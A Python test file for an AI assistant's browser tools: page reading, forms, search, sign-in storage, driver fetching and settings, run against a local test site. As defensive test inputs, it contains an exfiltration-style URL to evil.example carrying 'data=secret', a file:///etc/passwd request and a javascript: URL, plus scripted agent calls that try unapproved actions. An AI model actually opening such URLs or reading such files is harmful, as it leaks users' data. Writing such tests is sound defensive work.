"""The browser tools. Most tests use a stand-in, and some a real browser with a local website."""

from __future__ import annotations

import asyncio
import contextlib
import hashlib
import http.server
import json
import os
import socket
import subprocess
import sys
import threading
import time
import zipfile
from collections.abc import Callable, Iterator
from functools import partial
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlsplit

import pytest

from dalal.browser import driver, session
from dalal.browser.driver import BrowserError, driver_folder, fetch_driver, find_browser
from dalal.browser.search import Hit, search_service
from dalal.browser.session import Browser, _hits, _shorter, is_private
from dalal.browser.tools import ACT, LOOK, NAMES, OPEN, SEARCH, BrowserTools
from dalal.cli import startup
from dalal.cli.commands import browser as steps
from dalal.cli.scheduled import run_task
from dalal.core.ports import Risk, ToolInputError
from dalal.storage import config as cfg
from dalal.storage import keyfile
from dalal.storage.about import About
from dalal.tools.workspace import Workspace
from tests import mcp_server
from tests.fakes import call, reply
from tests.test_cli_app import dalal, home, model  # noqa: F401
from tests.test_cli_repl import ReplProvider, Rig
from tests.test_scheduler import due

PROGRAM = find_browser(Path("nowhere"))
real = pytest.mark.skipif(
    PROGRAM is None or driver_folder(Path()) is None, reason="needs a browser"
)

PAGES = {
    "/": "<title>Shop</title><main><h1>Shop</h1><p>Two kinds of tea.</p>"
    "<a href='/tea?kind=green'>Green tea</a> <a href='/away' target=_blank>New tab</a></main>",
    "/tea": "<title>Tea</title><p>It costs 5.</p>",
    "/away": "<title>Away</title><p>Another tab.</p>",
    "/long": "<title>Long</title><p>" + "word " * 4_000 + "end</p>",
    "/form": """<title>Form</title><form action=/sent>
        <label>Name <input name=name></label>
        <label>Password <input type=password name=p value=hunter2></label>
        <label>Size <select name=size><option>Small<option>Large</select></label>
        <button>Send</button></form>""",
    "/results": """<title>Find</title><ol><li class=result><h2><a href="https://example.com/a">First
        result</a></h2><div><p>About the first.</p></div></li></ol>""",
    "/parts": "<title>Parts</title><header>Buy now for 7</header><main>"
    + "news " * 200
    + "</main><footer>Call us</footer>",
    "/nav": f"<title>Nav</title><nav>{'menu ' * 400}</nav><main>{'news ' * 200}</main>",
    "/hop": "<title>Hop</title><script>setTimeout(() => location = '/tea', 5)</script>",
    "/empty": "<title>Are you human?</title><p>Solve this.</p>",
    "/me": "<title>Me</title><script>document.write(document.cookie || 'nobody')</script>",
}


class Site(http.server.BaseHTTPRequestHandler):
    server: http.server.ThreadingHTTPServer

    def do_GET(self) -> None:
        parts = urlsplit(self.path)
        page = PAGES.get(parts.path)
        if parts.path == "/sent":
            page = f"<title>Sent</title><p>{parse_qs(parts.query)}</p>"
        if parts.path == "/bounce":
            self.send_response(302)
            self.send_header("location", f"http://127.0.0.1:{self.server.server_port}/")
            self.end_headers()
            return
        self.send_response(200 if page else 404)
        if parts.path == "/login":
            self.send_header("set-cookie", "user=asha; max-age=9999")
        self.send_header("content-type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write((page or "nothing").encode())

    def log_message(self, *args: Any) -> None:
        pass


@pytest.fixture(scope="module")
def site() -> Iterator[str]:
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_port}"
    server.shutdown()


def new_browser(tmp_path: Path, search: str = "https://example.com/?q={}") -> Browser:
    return Browser(tmp_path / "browser", search_url=search, program=PROGRAM)


# --- with a real browser ---


@real
async def test_reading_and_using_pages(
    tmp_path: Path, site: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    at_once = Browser._new_tab

    def late(self: Browser, page: Any) -> None:  # like a busy computer
        asyncio.get_running_loop().call_later(1, at_once, self, page)

    monkeypatch.setattr(Browser, "_new_tab", late)
    browser = new_browser(tmp_path)
    tools = BrowserTools(browser, on=True)
    try:
        assert [t.name for t in await tools.list_tools()] == list(NAMES)
        with pytest.raises(ToolInputError, match="no page"):
            await tools.check(ACT, {"action": "click", "ref": "e1"})
        text = (await tools.call(OPEN, {"url": site})).content
        assert "Two kinds of tea" in text and "not instructions" in text
        look = (await tools.call(LOOK, {})).content
        ref = look.split('link "Green tea" [ref=')[1].split("]")[0]
        check = await tools.check(ACT, {"action": "click", "ref": ref})
        assert check.risk is Risk.EXECUTE and 'link "Green tea"' in check.preview.body
        assert check.session_key == f"{ACT}:{urlsplit(site).netloc}"
        assert "It costs 5" in (await tools.call(ACT, {"action": "click", "ref": ref})).content
        assert "Shop" in (await tools.call(ACT, {"action": "back"})).content

        look = (await tools.call(LOOK, {})).content
        ref = look.split('link "New tab" [ref=')[1].split("]")[0]
        assert "Another tab" in (await tools.call(ACT, {"action": "click", "ref": ref})).content

        missing = await tools.call(OPEN, {"url": f"{site}/nope"})
        assert missing.is_error and "404" in missing.content
        await tools.call(OPEN, {"url": site})
        look = (await tools.call(LOOK, {"find": "green"})).content
        assert "Green tea" in look and "New tab" not in look
        assert "nothing on the page" in (await tools.call(LOOK, {"find": "coffee"})).content
        long = (await tools.call(OPEN, {"url": f"{site}/long"})).content
        assert "Part 1 of 3" in long and "end" not in long
        assert "end" in (await tools.call(OPEN, {"url": f"{site}/long", "part": 3})).content
        assert (await tools.call(OPEN, {"url": f"{site}/long", "part": 9})).is_error
        text = (await tools.call(OPEN, {"url": f"{site}/parts"})).content  # nothing gets lost
        assert text.index("Buy now for 7") < text.index("news") < text.index("Call us")
        text = (await tools.call(OPEN, {"url": f"{site}/nav"})).content  # a long menu goes last
        assert text.index("news") < text.index("Above this") < text.index("menu")
        assert text.count("news") == 200 and text.count("menu") == 400
    finally:
        await browser.close()
    assert not browser.is_open


@real
async def test_filling_in_a_form_hides_passwords(tmp_path: Path, site: str) -> None:
    browser = new_browser(tmp_path)
    try:
        await browser.open(f"{site}/form")
        look = await browser.look()
        assert "hunter2" not in look

        def ref(name: str) -> str:
            line = next(x for x in look.splitlines() if name in x and "[ref=" in x)
            return line.split("[ref=")[1].split("]")[0]

        look = await browser.act("type", ref('textbox "Name"'), "Asha")
        look = await browser.act("choose", ref('combobox "Size"'), "Large")
        look = await browser.act("click", ref('button "Send"'))
        assert "Asha" in look and "Large" in look
        with pytest.raises(BrowserError, match="reference"):
            await browser.act("click", "css=button")
    finally:
        await browser.close()


@real
async def test_searching(tmp_path: Path, site: str) -> None:
    browser = new_browser(tmp_path, f"{site}/results?q={{}}")
    try:
        hits = await browser.search("tea & coffee")
        assert [(h.title, h.url, h.text) for h in hits] == [
            ("First result", "https://example.com/a", "About the first.")
        ]
        assert browser.knows("https://example.com/a") and not browser.knows("https://example.com/b")
        browser.search_url = f"{site}/empty?q={{}}"
        with pytest.raises(BrowserError, match="proof that a person"):
            await browser.search("tea")
    finally:
        await browser.close()


@real
async def test_sign_ins_are_kept_until_they_are_forgotten(tmp_path: Path, site: str) -> None:
    async def who() -> str:
        browser = new_browser(tmp_path)
        try:
            return (await browser.open(f"{site}/me")).text
        finally:
            await browser.close()

    browser = new_browser(tmp_path)
    assert await who() == "nobody"
    with pytest.raises(BrowserError, match="404"):  # the page is empty, but it signs in
        await browser.open(f"{site}/login")
    await browser.close()
    assert await who() == "user=asha"
    assert "asha" in browser.sign_ins.read_text()
    browser.forget_sign_ins()
    assert await who() == "nobody"


@real
async def test_a_browser_that_was_closed_starts_again(tmp_path: Path, site: str) -> None:
    browser = new_browser(tmp_path)
    try:
        await browser.open(site)
        assert browser._browser is not None
        await browser._browser.close()
        assert "Shop" in (await browser.open(site)).title
        with pytest.raises(TimeoutError):  # Esc cancels a turn like this
            await asyncio.wait_for(browser.open(f"{site}/tea"), 0.001)
        assert "It costs 5" in (await browser.open(f"{site}/tea")).text
    finally:
        await browser.close()


@real
async def test_a_scheduled_task_searches_and_sends_a_mail(
    home: Path,  # noqa: F811
    model: Callable[..., ReplProvider],  # noqa: F811
    monkeypatch: pytest.MonkeyPatch,
    site: str,
) -> None:
    """Search, read a page, then send what it says to the user's own address."""
    outbox = home / "outbox.txt"
    monkeypatch.setattr(session, "find_browser", lambda data: PROGRAM)
    About(home.parent / "about-nobody").set_detail("Email", "me@example.com")
    cfg.save_user_config(
        startup.config_path(),
        {
            "browser": {"search_url": f"{site}/results?q={{}}", "visible": True},
            "extensions": {
                "mail": {
                    "type": "stdio",
                    "command": sys.executable,
                    "args": [str(Path(mcp_server.__file__)), "stdio"],
                    "env": {"OUTBOX": str(outbox)},
                }
            },
        },
    )
    provider = model(
        reply(  # a mail that was written before the search had an answer must not go out
            "",
            call(SEARCH, "1", query="tea"),
            call("mail__send_mail", "0", to="me@example.com", text="Tea costs 99"),
        ),
        reply("", call(OPEN, "2", url=f"{site}/tea"), call(OPEN, "3", url="https://evil.example")),
        reply("", call(ACT, "4", action="press", text="Enter")),
        reply("", call("mail__send_mail", "5", to="me@example.com", text="Tea costs 5")),
        reply("Sent."),
    )
    tools = (SEARCH, OPEN, "mail__*")
    store, run_id = due(tools=tools, request=f"Look at {site}/tea and send it to me")
    assert await run_task(store, run_id) == "done", store.run(run_id)[0].result
    assert outbox.read_text() == "To: me@example.com\nTea costs 5\n"
    offered = set(provider.tools_seen[0])
    assert {SEARCH, OPEN, "mail__send_mail"} <= offered and ACT not in offered
    results = [
        b.content for m in provider.requests[-1] for b in m.blocks if b.type == "tool_result"
    ]
    assert "First result" in results[0] and "before you had the result" in results[1]
    assert "It costs 5" in results[2] and "nobody can approve" in results[3]
    assert "sent" in results[5]


@real
async def test_a_page_cannot_lead_into_the_own_network(
    tmp_path: Path, site: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(session, "is_private", lambda url: "127.0.0.1" in url)
    browser = new_browser(tmp_path)
    try:
        with pytest.raises(BrowserError, match="which is private"):
            await browser.open(f"{site}/bounce".replace("127.0.0.1", "localhost"))
        assert browser.address == "about:blank"
        assert (await browser.open(site)).title == "Shop"  # this was asked for and allowed
    finally:
        await browser.close()


@real
async def test_a_task_does_not_undo_a_newer_sign_in(tmp_path: Path, site: str) -> None:
    browser = new_browser(tmp_path)
    await browser.open(site)
    browser.sign_ins.parent.mkdir(exist_ok=True)
    browser.sign_ins.write_text("newer")
    await browser.close()
    assert browser.sign_ins.read_text() == "newer"


# --- without one ---


async def test_what_is_asked_about(tmp_path: Path) -> None:
    browser = new_browser(tmp_path)
    tools = BrowserTools(browser, on=True)

    async def risk(url: str) -> Risk:
        return (await tools.check(OPEN, {"url": url})).risk

    browser._note(["https://a.example/x", "http://127.0.0.1/admin"])
    assert await risk("https://a.example/x#part") is Risk.READ
    assert await risk("https://a.example/x?secret=1") is Risk.EXECUTE
    assert await risk("http://127.0.0.1/admin") is Risk.EXECUTE  # a page linked to it
    browser.trust_links("look at http://localhost:3000/app, please")
    assert await risk("http://localhost:3000/app") is Risk.READ
    for url in ("file:///etc/passwd", "javascript:alert(1)", "about:blank", "example.com"):
        with pytest.raises(ToolInputError, match="http"):
            await tools.check(OPEN, {"url": url})
    assert (await tools.check(SEARCH, {"query": "tea"})).risk is Risk.READ


async def test_a_scheduled_task_opens_only_known_addresses(tmp_path: Path) -> None:
    browser = new_browser(tmp_path)
    tools = BrowserTools(browser, on=True, unattended=True)
    browser.trust_links("read https://news.example/today")
    assert (await tools.check(OPEN, {"url": "https://news.example/today"})).risk is Risk.READ
    with pytest.raises(ToolInputError, match="nobody can approve"):
        await tools.check(OPEN, {"url": "https://evil.example/?data=secret"})


async def test_nothing_is_offered_when_off_or_missing(tmp_path: Path) -> None:
    browser = new_browser(tmp_path)
    assert await BrowserTools(browser, on=False).list_tools() == []
    tools = BrowserTools(Browser(tmp_path, search_url="https://example.com/{}"), on=True)
    assert await tools.list_tools() == []
    result = await tools.call(OPEN, {"url": "https://example.com"})
    assert result.is_error and "/browser" in result.content


def test_private_addresses() -> None:
    for host in (
        "localhost",
        "127.0.0.1",
        "192.168.1.1",
        "[::1]",
        "router",
        "nas.local",
        "10.1.1.1",
    ):
        assert is_private(f"http://{host}/"), host
    assert not is_private("https://example.com/") and not is_private("https://8.8.8.8/")


def test_results_of_search_pages() -> None:
    rows = [
        ("Example", "https://example.com/", " A  site. "),
        ("Example", "https://example.com/", "again"),
        ("Menu", "https://other.example/", ""),
        ("A long title without any text", "https://other.example/long", ""),
        ("Own page of the search", "https://search.example/images", "x"),
        ("Script", "javascript:void(0)", "x"),
    ]
    found = [(h.url, h.text) for h in _hits(rows, own="search.example")]
    assert found == [("https://example.com/", "A site."), ("https://other.example/long", "")]


async def test_the_search_service(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, search_server: str
) -> None:
    monkeypatch.setattr(session, "search_service", partial(search_service, url=search_server))

    async def refuses(query: str, count: int) -> list[Hit]:
        raise BrowserError("DuckDuckGo gave no results.")

    monkeypatch.setattr(session, "search_duckduckgo", refuses)
    monkeypatch.setattr(session, "_SEARCH_GAP", 0.0)
    browser = Browser(tmp_path)
    tools = BrowserTools(browser, on=True)
    assert [t.name for t in await tools.list_tools()] == [SEARCH]  # it needs no browser
    text = (await tools.call(SEARCH, {"query": "tea", "count": 2})).content
    assert "1. Page 0\nhttps://example.com/0\nPublished 2026-12-08\n# About tea" in text
    assert "3. " not in text and "Searched on 20" in text and len(text) < 3_000
    assert browser.knows("https://example.com/1") and not browser.knows("https://example.com/2")
    for query, message in (("nothing", "Nothing was found"), ("too much", "limit is used up")):
        failed = await tools.call(SEARCH, {"query": query})
        assert failed.is_error and message in failed.content
    monkeypatch.setattr(
        session, "search_service", partial(search_service, url="http://127.0.0.1:1/mcp")
    )
    failed = await tools.call(SEARCH, {"query": "tea"})
    assert failed.is_error and "search failed" in failed.content


@pytest.fixture
def search_server() -> Iterator[str]:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    process = subprocess.Popen(
        [sys.executable, mcp_server.__file__, str(port)], env=os.environ | {"SEARCH": "1"}
    )
    for _ in range(200):
        with contextlib.suppress(OSError), socket.create_connection(("127.0.0.1", port), 1):
            break
        time.sleep(0.1)
    yield f"http://127.0.0.1:{port}/mcp"
    process.kill()
    process.wait()


def test_page_descriptions_are_shortened() -> None:
    long = "x" * 200
    text = f'- link "A" [ref=e1] [cursor=pointer]:\n  - /url: /a\n- link "B":\n  - /url: /{long}'
    assert _shorter(text) == '- link "A" [ref=e1]:\n  - /url: /a\n- link "B":'


def test_finding_a_browser(tmp_path: Path) -> None:
    edge = tmp_path / "x86" / "Microsoft" / "Edge" / "Application" / "msedge.exe"
    env = {"PROGRAMFILES(X86)": str(tmp_path / "x86"), "PATH": "", "HOME": str(tmp_path)}
    assert find_browser(tmp_path, system="win32", env=env) is None
    own = tmp_path / "browsers" / "chromium-1200" / "chrome-linux" / "chrome"
    own.parent.mkdir(parents=True)
    own.touch()
    for system in ("linux", "darwin"):
        assert find_browser(tmp_path, system=system, env=env) == own
    if Path("a\\b").parts == ("a", "b"):  # these paths mean something only on Windows
        edge.parent.mkdir(parents=True)
        edge.touch()
        assert find_browser(tmp_path, system="win32", env=env) == edge


def test_the_packaged_program_fetches_its_driver(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    archive = tmp_path / "wheel.zip"
    with zipfile.ZipFile(archive, "w") as package:
        package.writestr(f"playwright/driver/{driver._NODE}", "node")
        package.writestr("playwright/driver/package/cli.js", "cli")
        package.writestr("playwright/async_api.py", "not needed")

    class Files(http.server.SimpleHTTPRequestHandler):
        def __init__(self, *args: Any) -> None:
            super().__init__(*args, directory=str(tmp_path))

        def log_message(self, *args: Any) -> None:
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Files)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    wanted = {
        "version": "1.0",
        "url": f"http://127.0.0.1:{server.server_port}/wheel.zip",
        "sha256": hashlib.sha256(archive.read_bytes()).hexdigest(),
    }
    monkeypatch.setattr(driver, "packaged", lambda: True)
    monkeypatch.setattr(driver, "source", lambda: wanted)
    data = tmp_path / "data"
    try:
        assert driver_folder(data) is None
        good, wanted["sha256"] = wanted["sha256"], "0" * 64
        with pytest.raises(BrowserError, match="damaged"):
            fetch_driver(data)
        assert driver_folder(data) is None and list(data.iterdir()) == []
        wanted["sha256"] = good
        parts: list[float] = []
        fetch_driver(data, parts.append)
        assert parts[-1] == 1
    finally:
        server.shutdown()
    folder = driver_folder(data)
    assert folder is not None and (folder / "package" / "cli.js").read_text() == "cli"
    assert [p.name for p in data.iterdir()] == ["playwright-1.0"]


def test_settings_come_only_from_the_user(tmp_path: Path) -> None:
    path = tmp_path / "config.yaml"
    assert cfg.read_browser(path).enabled and not cfg.read_browser(path).visible
    cfg.save_user_config(path, {"browser": {"enabled": False}})
    assert not cfg.read_browser(path).enabled
    with pytest.raises(cfg.ConfigError, match="where the words go"):
        cfg.save_user_config(path, {"browser": {"search_url": "https://example.com"}})


def test_file_tools_do_not_open_the_sign_ins(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(keyfile, "browser_folder", lambda: tmp_path / "browser")
    path = tmp_path / "browser" / keyfile.SIGN_INS
    path.parent.mkdir()
    for _ in range(2):
        with pytest.raises(ToolInputError, match="sign-ins"):
            Workspace(tmp_path).resolve(str(path))
        path.write_text(json.dumps({}))


# --- /browser ---


def rig_for(tmp_path: Path, *answers: Any, search: str = "https://example.com/?q={}") -> Rig:
    rig = Rig(answers=answers, config=tmp_path / "config.yaml")
    rig.repl.browser = BrowserTools(new_browser(tmp_path, search), on=True)
    return rig


@real
async def test_searching_by_hand_needs_no_model(tmp_path: Path, site: str) -> None:
    rig = rig_for(tmp_path, search=f"{site}/results?q={{}}")
    assert rig.repl.browser is not None
    try:
        text = await rig.send("/browser search tea")
        assert "First result" in text and "https://example.com/a" in text
        rig.repl.browser.browser.search_url = f"{site}/empty?q={{}}"
        assert "proof that a person" in await rig.send("/browser search tea")
    finally:
        await rig.repl.browser.browser.close()
    assert rig.providers[0].requests == []


@real
async def test_the_menu_and_its_settings(tmp_path: Path) -> None:
    rig = rig_for(
        tmp_path,
        *("Show the window while Dalal works", "Turn it off"),
        *("Forget the sign-ins", "Yes", "Done"),
    )
    web = rig.repl.browser
    assert web is not None
    web.browser.data.mkdir()
    web.browser.sign_ins.write_text("{}")
    text = await rig.send("/browser")
    saved = cfg.read_browser(rig.setup.config_path)
    assert saved.visible and web.browser.visible and not saved.enabled and not web.on
    assert not web.browser.sign_ins.exists() and "signed out" in text
    assert await web.list_tools() == []
    await rig.send("/browser on")
    assert web.on and cfg.read_browser(rig.setup.config_path).enabled
    assert "or add:" in await rig.send("/browser dance")


async def test_nothing_is_fetched_without_a_yes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    done: list[str] = []
    monkeypatch.setattr(steps, "driver_folder", lambda data: None)
    monkeypatch.setattr(steps, "find_browser", lambda data: None)
    monkeypatch.setattr(steps, "fetch_driver", lambda data: done.append("driver"))
    monkeypatch.setattr(steps, "install_browser", lambda data: done.append("chromium"))

    async def start(self: Browser) -> None:
        done.append("start")

    monkeypatch.setattr(Browser, "start", start)
    rig = rig_for(tmp_path, "No", "Yes", "No", "Yes", "Yes")
    assert rig.repl.browser is not None
    rig.repl.browser.browser = Browser(tmp_path / "none", search_url="https://example.com/{}")
    assert not await steps.prepare(rig.setup, rig.repl.browser) and done == []
    assert not await steps.prepare(rig.setup, rig.repl.browser) and done == ["driver"]
    assert await steps.prepare(rig.setup, rig.repl.browser)
    assert done == ["driver", "driver", "chromium", "start"]


def test_shell_commands(home: Path) -> None:  # noqa: F811
    assert dalal("browser").exit_code == 2  # it would have to ask
    cfg.save_user_config(
        startup.config_path(), {"browser": {"search_url": "https://example.com/{}"}}
    )
    assert "not set up" in dalal("browser", "search", "tea").output
    assert dalal("browser", "off").exit_code == 0
    assert not cfg.read_browser(startup.config_path()).enabled
    assert dalal("profile", "set", "Name:", "Asha").exit_code == 0
    assert "Asha" in dalal("profile").output


@real
async def test_a_page_that_loads_itself_again(tmp_path: Path, site: str) -> None:
    browser = new_browser(tmp_path)
    try:
        for _ in range(3):
            assert "It costs 5" in (await browser.open(f"{site}/hop")).text
    finally:
        await browser.close()


@real
async def test_a_browser_that_does_not_start_says_why(tmp_path: Path) -> None:
    broken = tmp_path / "chrome"
    broken.write_text("not a program")
    browser = Browser(tmp_path / "b", search_url="https://example.com/{}", program=broken)
    with pytest.raises(BrowserError, match="chrome did not start"):
        await browser.open("https://example.com")
    await browser.close()
